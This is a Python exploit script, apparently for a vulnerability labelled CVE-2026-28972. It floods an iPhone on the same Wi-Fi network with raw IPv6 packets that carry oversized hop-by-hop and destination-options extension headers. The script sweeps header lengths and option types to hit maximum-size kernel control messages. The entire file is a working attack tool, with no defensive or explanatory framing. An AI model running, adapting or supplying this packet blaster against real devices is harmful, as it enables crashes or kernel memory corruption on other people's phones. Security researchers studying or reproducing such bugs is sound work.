#!/usr/bin/env python3
# CVE-2026-28972 LAN trigger: blast crafted IPv6 packets with oversized
# extension headers at the iPhone's IPv6 address. Run on a PC in the same
# Wi-Fi network as the phone while AVETest is in its 120s listen window.
#
# usage: python ipv6_blast.py <target_v6> [iface_name] [count]
#   target: phone global IPv6, or link-local fe80::...%ifname
#   iface : PC interface name for link-local scope (e.g. "Wi-Fi", "Ethernet")
import socket, struct, sys, time

def csum(data):
    if len(data) % 2:
        data += b'\x00'
    s = sum(struct.unpack('!%dH' % (len(data) // 2), data))
    while s >> 16:
        s = (s & 0xffff) + (s >> 16)
    return (~s) & 0xffff

def build_packet(exts, payload=b''):
    """exts: list of (next_header_type, hdr_ext_len_byte, body_bytes)
       where body fills up to (len+1)*8 - 2 bytes after the 2-byte header.
       Last ext's 'next' is UDP(17)."""
    udp_len = 8 + len(payload)
    src = socket.inet_pton(socket.AF_INET6, 'fd00::1234')
    dst = socket.inet_pton(socket.AF_INET6, TARGET)
    # build ext chain first (need total payload len)
    ext_blob = b''
    n = len(exts)
    for i, e in enumerate(exts):
        nh_type, nh_len, body = e[0], e[1], e[2]
        nxt = exts[i + 1][0] if i + 1 < n else 17  # UDP
        total = (nh_len + 1) * 8
        hdr = bytes([nxt, nh_len]) + body
        hdr = hdr[:total - 2].ljust(total - 2, b'\x00')
        ext_blob += hdr
    paylen = len(ext_blob) + udp_len
    ip6 = bytearray(40)
    ip6[0] = 0x60
    ip6[4:6] = struct.pack('!H', paylen)
    ip6[6] = exts[0][0] if exts else 17
    ip6[7] = 64
    ip6[8:24] = src
    ip6[24:40] = dst
    # UDP header
    sport = 44444
    udp = struct.pack('!HHHH', sport, DPORT, udp_len, 0)
    pseudo = src + dst + struct.pack('!I3xB', udp_len, 17)
    ucsum = csum(pseudo + udp + payload)
    udp = struct.pack('!HHHH', sport, DPORT, udp_len, ucsum or 0xffff)
    return bytes(ip6) + ext_blob + udp + payload

def ext_options_body(n, fill=0x41):
    """PadN TLVs: type=1,len=N-2,data... repeated to fill n bytes."""
    out = b''
    while len(out) < n:
        take = min(255 + 2, n - len(out))
        if take < 2:
            out += b'\x00' * take  # Pad1
        else:
            ln = min(255, take - 2)
            out += bytes([1, ln]) + bytes([fill]) * ln
            if ln < take - 2:
                out += b'\x00' * (take - 2 - ln)
    return out[:n]

def ext_body_mixed(n, fill=0x41):
    """Router Alert(5,len2) + Jumbo(194,len4) first, then PadN fill.
    Non-pad options are the ones kernel saves into cmsgs."""
    head = bytes([5, 2, 0, 0, 194, 4]) + struct.pack('!I', 65535)
    head = head[:10]
    rest = n - len(head)
    if rest <= 0:
        return (head + b'\x00' * n)[:n]
    return head + ext_options_body(rest, fill)

def ext_body_zeros(n):
    return b'\x00' * n  # all Pad1

def ext_body_bigopt(n, fill=0x41):
    """One big unknown option type 0x1e (skip action) len<=255 chunks."""
    out = b''
    while len(out) < n:
        take = min(257, n - len(out))
        if take < 2:
            out += b'\x00' * take
        else:
            ln = min(255, take - 2)
            out += bytes([0x1e, ln]) + bytes([fill]) * ln
            if ln < take - 2:
                out += b'\x00' * (take - 2 - ln)
    return out[:n]

import os
TARGET = None
IFACE_IDX = 0
DPORT = 45678

def main():
    global TARGET, IFACE_IDX
    if len(sys.argv) < 2:
        print('usage: ipv6_blast.py <target_v6> [iface] [count]')
        sys.exit(1)
    TARGET = sys.argv[1]
    iface = sys.argv[2] if len(sys.argv) > 2 else None
    count = int(sys.argv[3]) if len(sys.argv) > 3 else 200

    scope = 0
    if '%' in TARGET:
        TARGET, s = TARGET.rsplit('%', 1)
        scope = int(s) if s.isdigit() else socket.if_nametoindex(s)
    elif iface:
        try:
            scope = socket.if_nametoindex(iface)
        except OSError:
            scope = 0
    # probe every non-loopback interface; blast via each that accepts sendto
    probes = []
    for idx, name in socket.if_nameindex():
        if idx == 0 or 'loop' in name.lower():
            continue
        try:
            ps = socket.socket(socket.AF_INET6, socket.SOCK_DGRAM, 0)
            ps.sendto(b'\x00' * 8, (TARGET, DPORT, 0, idx))
            ps.close()
            probes.append((idx, name))
            print(f'iface ok: {name} idx={idx}')
        except OSError as e:
            print(f'iface skip: {name} idx={idx} err={e}')
    if not probes:
        print('no working interface')
        sys.exit(1)

    socks = []
    hdrincl = getattr(socket, 'IPV6_HDRINCL', None)
    for idx, name in probes:
        s = socket.socket(socket.AF_INET6, socket.SOCK_RAW, socket.IPPROTO_RAW)
        if hdrincl is not None:
            try:
                s.setsockopt(socket.IPPROTO_IPV6, hdrincl, 1)
            except OSError:
                pass
        socks.append((s, idx, name))

    # ext header length bytes: packet must stay under MTU 1500.
    # total = 40(ip6) + (L+1)*8(ext) + 8(udp) + payload(4)
    # => L <= ~175. Focus 100..178 for max-size cmsgs.
    lens = [0, 8, 16, 32, 48, 64, 80, 96, 112, 128, 144,
            152, 160, 164, 168, 170, 172, 174, 176, 178]
    combos = []
    bodies = [ext_options_body, ext_body_mixed, ext_body_zeros, ext_body_bigopt]
    # control: plain UDP, no ext headers
    combos.append(([], 0))
    for t in (0, 60):
        for L in lens:
            body_len = (L + 1) * 8 - 2
            for bi, bf in enumerate(bodies):
                combos.append(([(t, L, bf(body_len), bi)], bi))
    # small chains with mixed body on first ext
    for L in (8, 16, 32):
        combos.append(([
            (0, L, ext_body_mixed((L + 1) * 8 - 2)),
            (60, L, ext_body_mixed((L + 1) * 8 - 2)),
            (43, min(L, 2), b'\x02\x00' + b'\x00' * (((min(L,2)+1)*8-2) - 2)),
        ], 99))

    print(f'target={TARGET} combos={len(combos)} count={count}')
    n = 0
    for c, tag in combos:
        pkt = build_packet(c, b'A' * 4)
        for i in range(count // len(combos) + 1):
            for s, idx, name in socks:
                try:
                    s.sendto(pkt, (TARGET, 0, 0, idx))
                    n += 1
                except OSError as e:
                    print(f'send err on {name}:', e)
            time.sleep(0.005)
        desc = f'type={c[0][0]} len={c[0][1]}' if c else 'plain-udp'
        print(f'  sent {desc} body={tag} total={len(pkt)}')
    print(f'done, {n} packets')

if __name__ == '__main__':
    main()
